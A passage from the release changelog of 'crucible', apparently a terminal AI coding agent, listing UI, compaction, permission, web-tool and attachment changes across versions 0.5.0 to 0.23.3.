`contextWindow` and `defaultContextWindow` still opt into a larger native window.

## [0.23.3] - 2026-08-26

### Fixed

**A background command tells the agent to leave it running.** Its result now
says completion is reported automatically and not to poll or wait, avoiding a
second command that watches work Crucible already watches.

## [0.23.2] - 2026-08-26

### Fixed

**Live session status now reflects what actually changed.** Tool results skip
standalone JSON braces and brackets, running-call dots blink without changing
colour, and resumed context percentages no longer gain room before compaction.
Compaction progress uses more of a wide terminal and shows a full `100%` frame
before returning to the turn.

## [0.23.1] - 2026-08-26

### Fixed

**OpenAI account web tools send a request their endpoint accepts.** `web_search`
and `web_fetch` sent the public API's valid short string form, which the ChatGPT
Responses endpoint refused; both now send the one-message list both accept.

**Prompts and file changes adapt when the terminal is resized.** Submitted user
prompts and the green and red blocks from `edit` and `write` are laid out again
at the new width instead of keeping the wrapping or clipping of the old one.

## [0.23.0] - 2026-08-26

### Changed

**A read outside the workspace is a question rather than a wall.** `read`,
`grep` and `glob` used to refuse any path that led outside the directory
crucible was started in; such a path is now put to you the way a command is,
and runs only on your yes. Writes outside stay refused, and an `ask` rule
naming a read inside the workspace now genuinely asks instead of refusing.

**A credential stored mid-session no longer unseats the provider answering
it.** `/login` for another vendor stores the key and says `/model` switches to
it; the provider and model in force go on answering. Only a session with no
provider is handed the one just logged in to.

**An answer of the ask panel may run to 500 bytes.** The 200-byte ceiling on
what an answer is called and on its one-line meaning kept cutting the calls a
model wrote, and the panel folds a long answer the way it folds the question.
Every text argument of `ask_user` now shares the one 500-byte ceiling.

**A specimen stands beside the answers.** Where the window holds both whole —
every answer unfolded, the widest specimen uncut — the box is drawn on the
right of the answers rather than under them, and a narrower window keeps the
old full-width rows below.

**The line being typed in the ask panel stays inside it.** A long answer used
to walk the cursor off the panel's edge; the line now slides under the cursor
so what is shown is the columns just behind it. And once taken, the row reads
back what was written rather than still offering *Something else*.

**The window reading starts at 100%.** The fixed cost every request carries —
the system instructions and the tool schemas — is now outside the percentage,
which measures the room the transcript may use. A session that has said
nothing reads `100% window left`, and `0%` is still exactly where automatic
compaction begins.

**`/clear` empties the screen with the context.** The transcript above the box
was said by the session being left, and a fresh session drawn under it read as
a conversation the agent had no memory of; what stands after a clear is the
welcome card a fresh start draws. What was said is still nothing like deleted:
the session is on `/resume`'s list, and picking it up brings it back whole.

**Inline code wears the theme's accent.** A command, a path or a name the
answer wrote in backticks used to share the grey a hint wears, and grey says it
can be skipped. It now stands out of the prose in every theme's own colour.

**A session picked up is the session, unmarked.** The rules, the heading and
the announcement a replay used to draw are gone: the screen is emptied before
the transcript goes back down, so there is no join for them to mark, and a
reader scrolling their own conversation no longer walks through a banner in the
middle of it. What stands at the top instead is the welcome card, so a
`/resume` draws exactly the screen a launch on that session would have.

**A pasted image is a marker, and a refused paste says why.** Ctrl+V now puts
`[image 1]` in the box rather than a long quoted path, the marker names the
same picture in any later prompt of the session, and a clipboard holding a
copied image file — a path or a `file://` address — pastes the picture it
points at. Where nothing readable is on the clipboard, the reason is written
under the box and the next keystroke clears it.

**The pinned directory row is gone.** The welcome card already names the root
the session stands on, so the row repeating it over the transcript spent a line
of every window saying what the reader had been told. The window is now four
bands, and the transcript has the row back.

### Fixed

**`grep` pointed at one file reads it.** A `path` naming a file rather than a
directory answered `nothing matched` whatever the file held, because the walk
could not open the one file it was rooted at.

**An answer cut off by the window stands in the transcript.** What streamed
before the cut used to be dropped when the loop went on to make room; it is now
written down with the reason it stopped, whether room is made or the stop is
handed back.

**Spend counts the recap.** The response that makes room is a response, and
what it cost used to be missing from the turn's figure; it is now added like
any other response of the turn.

**A recap whose connection broke says so.** The provider's failure used to
come back as the recap falling short, pointing at the model when the network
was the problem; it is now reported as what it was. A recap is also held to
the same 8 MiB ceiling any response's visible text is.

**A filesystem that cannot hold a lock still opens the session.** Taking the
claim's lock is best-effort now, because refusing sat on the path every start
and every resume walks; what the missing guard costs is two simultaneous
starts racing one bounded index replacement rather than anything in a log.

**A choice remembered into a config with no `output` block lands under its own
key.** Remembering the syntax theme used to write the block with the key
spelled `theme`, quietly restyling the wrong thing; the key written is now the
one being remembered.

**The account login's callback answers only its own attempt.** The loopback
page that hands the browser to the vendor now sits behind a token minted for
that attempt and carried only through your own terminal, so another local
account that can reach the port learns nothing and cannot complete the login
with a code of its own.

**A response body that stalls cannot hold the turn.** Reading a response now
honours <kbd>Esc</kbd> and gives the whole read two minutes, so a connection
that goes quiet — or trickles without ever closing — ends as a transport
failure instead of a turn that never comes back.

**A failed write cannot tear the session log in the middle.** A line cut short
by a full disk used to be followed by more lines, leaving a fragment replay
refuses partway through the log; the writer now finishes a line only its
newline was missing and writes nothing after a mid-line fragment, so a damaged
log is whole up to its tail and `--continue` carries every turn before the
cut.

## [0.22.1] - 2026-08-25

### Changed

**Tool schemas are generated from the bounds the code holds.** Every tool now
declares its arguments as one value that both renders the schema and names the
fields the parser reads, so a ceiling the code enforces and the sentence
describing it cannot drift apart. The schemas also state their numeric bounds
as `minimum` and `maximum` rather than prose alone.

## [0.22.0] - 2026-08-24

### Changed

**`/model` searches, and takes the effort with the model.** The picker is now a
shelf over the whole shell — a search line that narrows on a model's name or its
provider's, the providers beside the models they serve, and the rungs the marked
model takes on a strip underneath. A rung is asked of a model, so choosing one
and then being sent elsewhere to say how hard it should think was the same
question put twice; `/effort` is still the way to change the rung on its own. A
mouse lights the row it is over and a click marks it, so a double click takes a
model outright.

## [0.21.1] - 2026-08-23

### Added

**A picture outside the workspace can be named in the prompt.** An absolute path
is imported into the session's private attachment store before it is sent, so a
screenshot under Pictures needs no copy in the repository and survives the
original being moved or deleted. Quote a path that contains spaces. Ctrl+V
between turns imports an image directly from the operating-system clipboard.

## [0.21.0] - 2026-08-23

### Added

**A picture the agent asks for comes back as a picture.** `read` on a `.png`,
`.jpg`, `.gif` or `.webp` hands the file back to be looked at rather than
refusing it as not text, so the model can go and find a screenshot instead of
waiting to be handed one. One over the 4 MB a request carries is still refused,
and a model that does not read pictures gets the answer with a row saying what
stayed behind.

## [0.20.1] - 2026-08-23

### Fixed

**A file the model being asked does not read stays behind, and a row says so.**
Switching model mid-session used to send the pictures already in the transcript
to a model with no word for them, which reaches the vendor labelled as something
it is not. Each request now goes out without them and names them where its
answer arrives.

**A tool result's files survive `--continue`.** The line recording a result now
carries the files it showed, so a resumed session hands the model back what it
was looking at rather than the text alone. The session format moves to 7 for it,
and a log this build writes is refused by an older one rather than replayed with
the files quietly dropped.

## [0.20.0] - 2026-08-23

### Added

**A picture named in the prompt goes with it.** Write the path and the file is
sent as a picture rather than as text, with no question to answer first — you
typed it. Where the model or the protocol will not take it, a line says which of
the two said no and what changes the answer — [what a model can
read](docs/providers/reading.md) is the table that decides.

**A request that could not carry every picture says which ones it left.** A row
per file arrives with the answer, naming what the model did not get to look at
and saying it can be read again. The older pictures lose their bytes rather than
the turn losing its answer, so the only thing to do about it is to ask again.

**A PDF named in the prompt goes with it too, where the protocol has a shape for
one.** Anthropic and OpenAI requests carry it as the document each of them reads;
MoonshotAI's have none, and the line saying so arrives at the prompt rather than
as a refusal you paid for. Nothing counts pages — the size a request may carry
is what decides.

**A document `read` cannot open says what would turn it into text.** A Word
document, spreadsheet, slide deck, e-book or PDF is refused with a converter
that is actually on your machine, ready for `bash` to run; where you have none,
the answer says which to install. A file whose name says nothing about it is
refused as before.

**A converted document's pictures can be looked at.** Where the converter named
is one that writes them out, the refusal says so: the pictures land beside the
text in `converted-media/`, and each is a file you can name in a prompt on a
model that reads pictures. A converter that flattens a picture into its caption
promises nothing about one.

**A video is read as the frames pulled out of it.** `read` refuses one by
naming `ffmpeg` to sample it and `ffprobe` to say how long it is first, so the
rate is chosen from the duration rather than guessed — and the frames that come
out are pictures, which every model crucible offers can look at. Both are found
where a package manager documents its shims, not only on the `PATH`.

## [0.19.0] - 2026-08-23

### Added

**Slash commands act while a turn is running.** A line starting with `/` is
no longer only for the space between turns. Typing `/` over a running turn
opens the command list above the box, walked with the arrows as at the prompt,
and what Enter does depends on the command: `/theme` and `/help` run at
once, panel and all, with the transcript going on behind them; `/model` is
picked and confirmed now but applied to the next turn, since it cannot reach
the runner answering this one; and the rest, which move the session a running
turn owns, are refused with a panel that says why. A `Shift-Tab` pressed
mid-turn now steps the permission mode the *next* turn runs under, held until
the runner is back, rather than being dropped.

### Fixed

**The permission-mode hint under the prompt no longer changes during a turn.**
It remains `(shift+tab to cycle)`, which is now actionable mid-turn, instead of
replacing it with Return and Escape instructions. Escape is already named on
the working row above the box.

**A panel stood over the prompt clears the transcript map beside it.** The box
was covered but the `transcript map` door on the same band was not, so a
standing panel showed a door reporting on a screen it owned. The row goes blank
with the box for the panel's length and returns as it was, for every panel.

### Fixed

**The remaining-window percentage now reaches zero at automatic compaction.**
The room reserved for the next answer and its tool results was counted by the
compaction boundary but not by the reading, so a 256k window visibly began
making room at 13%. The percentage now measures the transcript's usable part of
the window: `0%` is the same safe boundary that starts compaction, with the
reserve still intact rather than the model's literal context exhausted.

**The running-command count under the box answers a click while a turn is
still running.** The count is the one thing on that row that can be acted on,
but a click on it moved nothing until the turn ended — the key that opens the
list means backgrounding mid-turn, so the mouse is the way in. It stands the
same list as between turns now. The count also stays live: a command that
begins or ends while the turn waits on it no longer leaves a stale number.

## [0.18.1] - 2026-08-22

### Fixed

**Pointing at a result the transcript cut short lights that one, and not every
one on screen.** Every row of the result under the pointer takes your own
foreground while the rest of the transcript stays in the quiet it was in, so
what lights is what a click there opens. <kbd>Ctrl+O</kbd> still reaches every
result the session cut, wherever the pointer is.

**The prompt keeps what matters visible without giving up the line you wrote.**
It always reports remaining-window state — in the top border when framed, in the
existing status row when bare, and as `window unknown` until a model supplies a
denominator. The running-command count shows when it can be pointed at, prose
wraps on whole words, and a paste over 1,000 characters stands as one atomic
label while copy and send retain its exact text.

## [0.18.0] - 2026-08-21

### Added

**A command that ends on its own starts the turn it needs.** A model that left a
build running and yielded was waiting on the machine, and the ending only ever
reached it at the top of a turn nobody was going to type. Everything that ended
arrives in one turn, and the line half-written in the box is untouched.

**A temporary map crosses a long transcript in one gesture.** The fixed bottom
row offers `transcript map →` below the prompt status; under the pointer the
exact theme accent becomes a compact background behind contrasting text. Click,
then drag from the first retained row to now or land on a prompt mark. The wheel
adjusts both transcript and map together, the control returns after three idle
seconds, and the map takes no key.

### Changed

**A result the transcript cut short lights when you point at one, and they all
light together.** At rest they read as the quiet rows they are; with the pointer
anywhere on one, every result with more behind it takes your own foreground at
the same moment. None of them wears a ground, because the question a pointer
asks is what here can be opened rather than which row it is on.

**The model is back under the box, at the right of the row that was already
there.** It sits beside the keys that change it rather than a screen away from
them, and the row along the top keeps the working directory alone. Where the
window is too narrow for both ends, the model gives way whole and the mode keeps
its place.

### Fixed

- **A letter held with Shift as well is a different key.** Every binding here
  is Control and one letter, and asking your terminal to spell modified keys
  distinctly is what let a shifted one through: `ctrl+shift+c` reached the
  prompt as `ctrl+c`, throwing away the line and offering to leave.

- **A session picked up comes back as the session it was.** Every result the
  replay had to cut lights and opens on the key over it, the same way it did
  live — the rows were drawn through the live builder and never held, so none of
  them was offering anything.

- **A session picked up says how much window is left straight away.** A log now
  records what each request carried, so the row states it the moment the session
  comes back instead of after its next answer. Picked up under other
  instructions or another set of tools, the reading is about a request this run
  would not send and the row waits as before.

- **The session picked up replaces the screen rather than following it.** The
  transcript is emptied first, so scrolling back walks one conversation instead
  of leaving one and entering another at a point nothing marks.

- **The schema a strict validator will compile.** The blocks a user keys said
  what an unknown name has to be with a pattern, and that pattern also matched
  the names crucible declares beside it — legal, and refused by the registry
  that serves the file. `additionalProperties` says it instead, and
  `propertyNames` keeps the `$` prefix for the standard.

## [0.17.0] - 2026-08-21

### Added

**A session that ends says where its transcript went.** The screen crucible
draws on is borrowed and handed back, so the last thing it writes is the file
the transcript is in and the command that picks the session up. A log that
stopped being written says so beside the file, and a run that borrowed no
screen says nothing at all.

**A result the transcript cut short lights up when you point at it.** The row is
the thing a click opens, so pointing at one now shows which rows answer a click
and which are only text. Nothing else on the window lights, because nothing else
would answer.

**A row along the top of the window says where the session is.** The working
directory at the left, and the provider, model and rung at the right, standing
for as long as the session does. The row under the box is now only about the
next key — the mode, the key that steps it, and what is still running.

**The schema says what a key falls back to.** `output.color`, `theme`,
`syntaxTheme`, `glyphs`, `toolDetail`, `input.send`, `permissions.mode`,
`compaction.when` and `updates.check` now arrive in an editor with the answer
crucible uses when nothing set them. A key crucible has no answer for — a
context window, an effort, a reserve — still carries none.

**A drag over the window selects what it covers.** The rows light as the
pointer crosses them and letting go puts them on the clipboard, over the
transcript, the row above the box and the box itself alike. Scrolling or
resizing lets the selection go, since both move the words out from under it.

**The schema names the variables crucible reads for itself.** `env` still takes
any name, but `CRUCIBLE_CODE_MOUSE_SCROLL_SPEED` now arrives with the `6` it
falls back to and the range it accepts, so an editor completes it and marks one
out of range as you type.

**A result that was cut lights the way back into it.** The key at the end of the
row is drawn in the accent now, the way the count of what is still running is
under the box, so a result with more behind it looks different from a line with
nothing behind it. Clicking that row opens the same view the key does.

### Fixed

**The welcome card is drawn again when the window changes size.** It used to
keep the shape it was folded into at launch, so a window taken wider left it in
a column down the left and a narrower one cut it in half. Everything else a
component laid out is still clipped rather than refolded.

**A background command that ends on its own still says how it ended.** The line
used to be clipped whole, so a long command took every column and the words
after it — whether it finished, and how much it had printed — were the part cut
off. The command gives up the room now, and the row keeps what nobody can go
back and ask for.

## [0.16.0] - 2026-08-21

### Changed

**crucible draws on a screen of its own.** The box and the row above it stay
where they are while an answer arrives, the transcript scrolls under a wheel
rather than under the terminal's, and an answer that fills the window no longer
eats the box away from the top. The screen is handed back when the session ends
and what was on it goes with it — the session log still holds every word, and
`--continue` still opens it.

## [0.15.0] - 2026-08-21

### Added

**Ctrl+Y copies the line in the box.** Dragging over a prompt takes the picture
of it — a border down each side and blank ground out to the last column — which
is not something a terminal can be asked to do better. The key sends the text
itself, exactly as typed and with its breaks intact, and the row under the box
says it went.

**A backslash on the end of a line opens the next one.** Press Return after it
and the backslash goes, the box grows a row, and the prompt is still yours to
finish. Shift+Return needs a terminal that agreed to spell a modified key apart,
and Alt+Return and Ctrl+J are two more bindings to have been told about; this is
the one that asks the terminal for nothing and is already in the fingers of
anybody who has used a shell.

### Changed

**The whole queue goes to one turn rather than a turn each.** Lines typed behind
a turn are one thing you wanted said, and answering the first before the model
had read the third meant working to a question you had already added to. The
oldest is now the turn's prompt and the rest are handed to the same turn before
it asks anything; each stays its own message, in the order it was typed.

**A queue stood open with Ctrl+Q is nobody's but yours until you close it.** The
turn above goes on writing and takes none of those lines, so a prompt you are
part-way through editing cannot land in the transcript where it can no longer be
taken back. Closing the view releases the batch at once, and Esc while it stands
closes it rather than interrupting the turn.

**The prompt box is framed in one colour, whatever permission mode is in
force.** The mode's own sentence under the box keeps its ramp, so the screen
still says which one you are in — but the border is the largest thing on it and
is up in every frame, and a hue meaning *be careful* stretched along it had
stopped being a warning by the second prompt.

### Removed

**`output.mouse` is gone, and so is holding the mouse all session.** Selecting
with a drag and scrolling with the wheel are the terminal's again, everywhere,
with nothing held and nothing configured — a terminal forwarding buttons is not
using them itself, and neither was worth what it cost. A list or a panel still
takes the pointer for as long as it stands, and a document naming the removed
key now fails to parse.

### Fixed

**The prompt row takes its background on every terminal, not just the few that
answer.** The band was blended off the colour the terminal reports when asked,
and most terminals never answer — the question is not widely implemented — so
most readers saw no band at all. Where nothing answers, the step is now taken
off the background the theme in force is drawn for, which is the assumption
every other colour on screen already makes; a terminal that does answer still
wins.

**The card names the backslash rather than a key some terminals swallow.** Its
tips row said `shift+enter`, which is the one entry there that could be untrue
on the terminal reading it. It now names the two keystrokes every terminal
sends.

**The welcome card is laid out again every time the window changes size.** It
was written straight into scrollback, where a card is artwork the terminal
re-wraps and nobody can redraw — so a drag left its two columns shredded across
the rows above the box. It now stands with the box until the first prompt is
read, and is written down only where the window no longer has room for both.

**A window dragged narrower leaves nothing of the box behind.** The rows on
screen are re-wrapped by the terminal as the window shrinks, so a rewind counted
in rows drawn stopped short of the top and stranded what it did not reach — one
more trail of half a prompt box and half a status row per step of the drag. How
far a rewind reaches is now measured against the width the window has.

**A terminal that spells a break in full no longer opens two lines for it.** The
second byte of a carriage return and line feed is the byte Ctrl+J is, and Ctrl+J
opens a line here in its own right — so one key bound to send the pair left a
blank row behind every line it opened, and a blank first row on the prompt after
every one it sent. The pair is one break, which is the rule a pasted block was
already read by.

**Which press finishes a prompt is `input.send` while a turn is running too.**
Return was answered before the editor saw it, so on the arrangement that exists
for a terminal keeping Shift+Return to itself the bare key queued a line the
reader had asked to break, and the modified key — the one that does send — was
dropped on the way back.

**The panel naming queued prompts is drawn like the box under it.** Its rows
were padded to a width that had already spent a column on the left border, so
the right-hand side of the frame stepped in and out against the box below.
It now takes its border arithmetic from the box, stands off the working row by
a blank, and gives the frame up in the same narrow window the box does.

**A prompt the running turn worked in stops waiting behind it.** A line typed
mid-turn is offered to the turn and queued behind it, and until now it stayed
queued even once the turn had taken it — so the panel above the box named a
prompt that was already in the transcript, and ran it a second time. The turn
now says which lines it reached, and those leave the queue.

## [0.14.0] - 2026-08-21

### Added

**A list and a quote are read out of an answer rather than shown as their
markers.** Every bullet opens with the same mark whichever of `-`, `*` or `+`
the model wrote, nesting is kept, and a quoted line gets a bar down its left and
goes quiet. Both marks come out of the set `output.glyphs` names.

**One marker is emphasis and two are weight, rather than both being weight.**
`*leant on*` is now slanted and `**loud**` stays raised, which is what markdown
has always meant by them and what a model writes expecting to be read that way.
A terminal without italics ignores the slant and the phrase reads as the prose
around it.

**A link in an answer is read rather than shown as its markers.** The words are
underlined and the address follows them in brackets, quietly, so a reader can
copy it or click it in a terminal that finds its own links. A bracket that was
never a link — an index, a `[TODO]`, one the line ended before it closed — is
left exactly as it was written.

**A task in an answer is drawn as a task.** `- [ ] a thing` and `- [x] a done
one` get a box in place of the bullet, and a finished one goes subdued and
struck through — the same marks a plan is drawn with, because it is the same
thing. The brackets have to open the item, so `- see [TODO] here` is left alone.

**A table in an answer is drawn as a table.** The bars become one rule between
the columns and one under the header, each column is as wide as the widest thing
in it, and the row of dashes decides which side a column is drawn against. A
table wider than the window gives up its widest column until it fits.

**A phrase an answer took back is drawn with a line through it.** `~~this~~`
is struck rather than shown with its tildes, and struck rather than dimmed,
because a retraction is still being read. Exactly two tildes: `~/Projects` and
`~40` are left where they were.

**A line of dashes in an answer is a rule across the window.** Three or more
`-`, `*` or `_` alone on a line become one line drawn edge to edge, which is
what a model means by them. Two are not enough, and `a --- b` is left alone.

### Fixed

**A multi-line prompt and a multi-line paste, which 0.13.2 announced and neither
of which reached a terminal.** Both were built and neither was asked for: a
terminal spells Shift+Enter no differently from Enter and marks no paste unless
told to, so the editor's answers to them were never reached — and a paste's
breaks are carriage returns, which it dropped. Alt+Enter and Ctrl+J now say the
same thing where a terminal declines, and the wheel walks a list rather than
meaning nothing while the pointer is held.

**A pasted tab keeps its indentation.** A tab was dropped with the rest of what
a terminal can hide in a paste, so a snippet written with tabs arrived flat --
in the box and in the prompt that was sent. It now arrives as the four columns
it stood for.

**An answer wraps at a space rather than through a word.** A line longer than
the terminal used to break wherever the edge fell, leaving words in halves on
two rows. It now ends at the last space that fits, and only a word no row could
hold is still broken where the row ends.

**A wrapped item continues under its own text.** An item longer than the
terminal used to carry on at the edge, under its own bullet, which reads as a
new item rather than as more of one. It now hangs under the words it belongs
to -- a bullet, a task's box, a quote's bar or a number and its dot.

**A blank row no longer opens in the middle of an answer.** A row is complete
the moment its newline arrives and belongs to the terminal by the next delta,
so between one row and the next the live region holds nothing — which is also
what the boundary between two blocks looks like, and the separating row was
spent again on every list item and every line of a plan.

**Two blank rows no longer open where one belongs.** The row separating an
answer from what comes next was spent again whenever a paragraph break landed
on the edge of a delta, which for a model writing a word at a time is most of
them. What decides the row is now the last row written rather than whether the
piece of the wire that wrote it carried anything.

**A block fenced with tildes is a block.** `~~~` was written into the answer as
three tildes and everything between them was read as prose, so a block written
that way lost the markers its code was made of. A block is now closed by the
marker that opened it, and backticks inside one are backticks.

**A fenced block indented under an item opens where it should.** The spaces in
front of the fence used to be written into the answer -- stitched to the front
of the block's first row, and to the item after it. They now go with the fence
line they were part of.

**A marker inside a code span stays where it was.** `` `*ptr` ``, ``
`_private` `` and `` `**kwargs` `` lost the characters that carry their
meaning, and the emphasis one of them opened ran on past the span. Between two
backticks nothing but the closing backtick is a marker now.

**A marker the answer escaped is drawn as itself.** `\*literal\*` lost both
stars and leant the words between them. A backslash in front of a marker now
draws the marker and goes; in front of anything else -- `C:\Users`, `\d+` -- it
stays where it was.

**An underscore standing in for a value keeps it.** `Ok(_) | Err(_)` was drawn
as `Ok() | Err()`, because a bracket either side of an underscore is not
whitespace and that was all the rule asked for. Emphasis now opens only where a
word starts after it.

**Emphasis that runs over a line break is read as one phrase.** A bold or
leant-on run opened on one line and closed on the next used to lose its opening
marker and print its closing one into the prose. It now carries across the
break, and no further than the paragraph it was written in.

**An address written bare is drawn as the link it is.** A `https://` or
`http://` address in prose now wears the link's own colour, and arrives exactly
as it was written -- `/_private` and `/*/` used to lose the characters that
carry their meaning. A full stop after one stays with the sentence.

**A marker the message ended on is no longer eaten.** An answer whose last delta
stopped on a `*` or a `~` lost it: the run was held for the character that says
what it was, and the message ended before one arrived. It now settles against
the end of the message exactly as it would against a line break.
## [0.13.2] - 2026-08-20

### Added

**The prompt takes many lines, a real paste, and a click that places the
cursor.** A newline is a character the box grows a row for — inserted with
Shift+Enter or Alt+Enter, or pasted whole now that bracketed paste keeps a
block's breaks instead of reading each as a Return. Clicking in the box puts
the cursor where the pointer was, on the line and column it landed on.

**The prompts waiting behind a turn are a panel, and a line sent mid-turn
steers it.** Rather than a single `Next:` row, the queue now names what fits
in a box of its own and counts the rest; Ctrl+Q opens the whole list, where a
line can be taken back into the editor. A prompt sent while a turn runs is
worked into that turn at the next exchange — the agent adjusts course instead
of finishing a plan already moved past — and is still answered as its own turn
after.

**The list of background commands answers the mouse.** A click on a command's
row marks it, and a click on the row already marked opens what it has printed.

### Fixed

**A background command that ends mid-turn is announced.** It was reaped and
counted — the row under the box moved — but the line saying why was dropped.
The line is now written the moment the beat finds it, the way one that ended
between turns is. The model is told as it always was, at the top of its next
turn.

**A compaction that freed room no longer reads as freeing none.** When pruning
old tool results made room but the recap that followed came out near-neutral,
the whole compaction was misread as fruitless — and two of those stopped a
turn for a full window that had room all along. The room is measured before
anything moves, so a freeing prune counts as the progress it is.

**The window-left reading has a row of its own above the box.** It rode
against the far end of the row a turn runs on, inside the thinking block
rather than where it is looked for. Between turns it always stood on its own
row directly over the box; now it stands there during a turn too, and still
moves as the turn spends the window down.

## [0.13.1] - 2026-08-20

### Fixed

**The compaction row moves while it has nothing to measure.** While the recap
request is out and the model is still reading the session — seconds on a full
window — the row under the word now turns a mark on the beat, the same face the
word above it wears, instead of holding still until the first word of the recap
arrives. The bar appears when there is something to measure and moves with what
streams back; the stillness that read as stuck before it did is gone.

## [0.13.0] - 2026-08-20

### Changed

**Compaction keeps what matters and drops the rest.** When the window fills,
the recap now follows a fixed shape — goal, decisions, changes, state — that a
free-form summary could quietly leave a category out of, and the tail kept
word for word is bounded in tokens rather than counted in turns, so a turn
that is mostly tool output can no longer carry the kept span past the window
on its own. Before paying for the recap, crucible first clears old tool
results — the bulkiest thing in most sessions — at no cost in a request, and
only summarizes what is left; the originals stay in the session log, and a
continued session clears them again so the model is never re-sent what it
stopped seeing. The recap also tracks the files the session touched and
carries that list forward across compactions, so the rebuilt session keeps the
paths and re-reads only what it needs.

### Fixed

**`k3-256k` compacts at the window it is actually served at.** The model table
listed it only under its full-size key, so a session on it ran with no known
window — no reading on screen and no compaction until the provider refused a
request. It now ships at 262,144 tokens.

## [0.12.0] - 2026-08-20

### Changed

**A turn is bounded by the model's window, not by counting what it does.** The
four per-turn caps are gone, and with them the failure that ended a turn on a
count and named a vendor for a bound that was crucible's own. When there is no
longer room for another exchange, crucible replaces what is behind you with the
model's own notes on it and the turn carries on; `/compact` does the same when
you would rather choose the moment. Nothing freezes while the notes are being
written — the box takes your next line and sends it once there is room, and
escape stops them and leaves the session exactly as it was.

### Added

**Picking up a large session asks first.** `--continue` and `/resume` on one
past `compaction.askOnResume` offer notes, all of it, or an answer that stops
the question being put again; escape carries it whole, which is the answer that
changes nothing.

**A session you pick up comes back on the screen it left.** The transcript is
drawn above the box before the first prompt — your lines, the model's prose as
the markdown it is, every call and what it answered — through the same builders
a live turn draws through, so it arrives in the colours you are reading in now.
A recap is drawn as the notes it is rather than as something you typed.

## [0.11.2] - 2026-08-19

### Fixed

- **Every component is drawn for the window it is on.** A resize that arrived
  while a view of a cut result stood over a running turn went to the view
  instead of to the renderer, so the rest of that turn was drawn and rewound at
  a width the terminal no longer had — and the same press was passed over
  entirely by a question put a row at a time. Two panels also had one row apiece
  built from a sentence and never cut to fit, which reached past the edge of a
  narrow window.

## [0.11.1] - 2026-08-19

### Changed

- **A release may now go out without the FreeBSD archive.** There is no FreeBSD
  machine to build on, so that one is built inside a virtual machine, and when
  that machine does not come up the other six platforms are published rather
  than held back with it. Getting started says what to do on the release where
  it is missing; every other platform still blocks a release by its absence.

## [0.11.0] - 2026-08-19

### Added

- **Themes, and a prompt row you can find.** `/theme` picks the colours crucible
  draws with — dark, light, either of them off the red-green axis, or only the
  sixteen your terminal already has — and stands a specimen beside the list,
  redrawn in whichever one your mark is on; `auto` reads your terminal's own
  background and follows it. The row your own prompt is left on now takes a
  ground blended off that background, so it is never a colour crucible chose,
  and a blank row parts it from the answer above.
- **Fenced code is syntax-highlighted.** A block whose fence names a language —
  ```` ```rust ```` — is read and drawn in more than one colour, and `/theme` has a
  second list for which theme reads it: Monokai Extended, GitHub, Dracula, Nord,
  gruvbox and the rest. A fence that named nothing, or something crucible does
  not know, is drawn exactly as it was before.

## [0.10.0] - 2026-08-19

### Added

- **A tool that asks you.** `ask_user` puts questions to the person at the
  keyboard and waits, so the agent can settle a fork it cannot read its way out
  of instead of guessing. Answers are chosen on a panel where the prompt box
  was, with a specimen under any answer whose subject is a shape rather than a
  word. Leaving it unanswered is a result rather than an error, and a run with
  no terminal does not carry the tool at all.

### Fixed

- **A fixture is a directory of its own.** Two tests naming one fixture shared a
  tree, so the second's setup deleted the first's workspace while it ran and a
  command spawned inside it could not start. It read as a flaky `bash` test and
  was not one.

## [0.9.1] - 2026-08-18

**Nothing in crucible changed.** A contributor-facing tidy-up: the rules moved
out of `CLAUDE.md` into `.claude/rules/`, and a test that measured the CI
machine rather than the code was rewritten.


## [0.9.0] - 2026-08-18

### Added

- **Tools the agent looks up rather than carries.** `todo_write`, `web_search` and
  `web_fetch` are no longer sent with every request; the agent finds them with
  `tool_search` when it needs them. That is 14% off what each request carries, at
  the cost of one round trip the first time a session wants one.

## [0.8.1] - 2026-08-18

**Nothing in crucible changed.** This republishes 0.8.0, whose release never
appeared: the workflow held publication behind a benchmark job that hung, and a
tag cannot be moved. If you already have 0.8.0 you have this. The build now
publishes without waiting on that job, and the job runs on the image the rest of
CI uses rather than the one it hung on.


## [0.8.0] - 2026-08-18

### Added

- **Every provider reaches the web now.** Moonshot gains both tools through Kimi
  Code's own search and fetch services, and a ChatGPT plan gains search — it was
  withheld on the mistaken grounds that a refusal there would end the turn, which
  is true of a turn's own request and not of the separate one a search makes.
  OpenAI gains `web_fetch` too, through the one action its search tool has for
  opening a page, confined to the host you approved — what comes back there is
  the model's rendering of the page rather than the page. The only credential
  left without either is a Moonshot key issued against the open platform rather
  than Kimi Code.


## [0.7.0] - 2026-08-18

### Added

- **crucible can reach the web.** `web_search` answers a query with addresses and
  extracts; `web_fetch` reads one page. crucible makes the request itself, through
  the credential you already set, so both are calls the permission engine puts to
  you — asked in `ask` and `allowEdits`, allowed under `fullAccess` — and a rule is
  written about the host: `web_fetch(docs.rs)`. What it costs: on an API key a
  search is billed by your provider, and on a subscription it is part of the plan.
  Anthropic serves both tools and OpenAI serves the search; where nothing can
  answer a tool, it does not appear. [Reaching the web](docs/tools/web.md) has the
  prices, the rules and what a fetched page is not trusted to say.

## [0.6.0] - 2026-08-18

### Added

- **A command can be left running.** A dev server no longer costs a turn its whole
  timeout. `bash` takes `background`, and <kbd>Ctrl</kbd>+<kbd>B</kbd> puts down a
  command you did not expect to be long — either way the call is answered, the turn
  goes on, and the process keeps running. The row under the box counts what is
  still running and the same key lists them, where <kbd>Enter</kbd> shows one and
  <kbd>x</kbd> ends it. What it costs: at most four at once, and a fifth call is
  refused rather than started where nobody can see it. `/clear` leaves them alone —
  a running server is a fact about your machine, not about the conversation — and
  crucible exiting ends every one of them, however it leaves, except on a signal
  that runs no cleanup at all. One that ends on its own says so in a line at the
  moment it happens, and the model is told at the top of its next turn.

- **A running command says what it is doing.** A build that takes two minutes
  used to say only that it was running for two of them. Its last five lines now
  stand under the call, with a row under them counting every line and every byte
  it has printed, and <kbd>Ctrl</kbd>+<kbd>O</kbd> stands the whole of what has
  arrived so far — the key that already showed a finished result whole. What it
  costs: six rows over the box while a command runs, and they are the first thing
  a short window gives up, before the call line or the row saying the turn is
  running. Nothing is written into your scrollback for it, so the result below is
  still the only copy of the build log. A command writing over one line rather
  than adding lines stays one row, and one printing faster than the screen can be
  read has rows skipped, which the count row is what says — what the model is
  sent is unchanged either way.

## [0.5.0] - 2026-08-18

### Added

- **The agent writes down its plan, and you read it above the box.** A seventh
  tool, `todo_write`, puts down a list of at most 64 tasks, each a line and each
  `open`, `doing` or `done`; the panel over the prompt draws the one under way
  first, then what is open, then what is finished. It asks nothing, because it
  reaches no file and starts no process. What it costs: four rows and up to seven
  tasks of the window, and only once a plan has been written — `ctrl+t` shows the
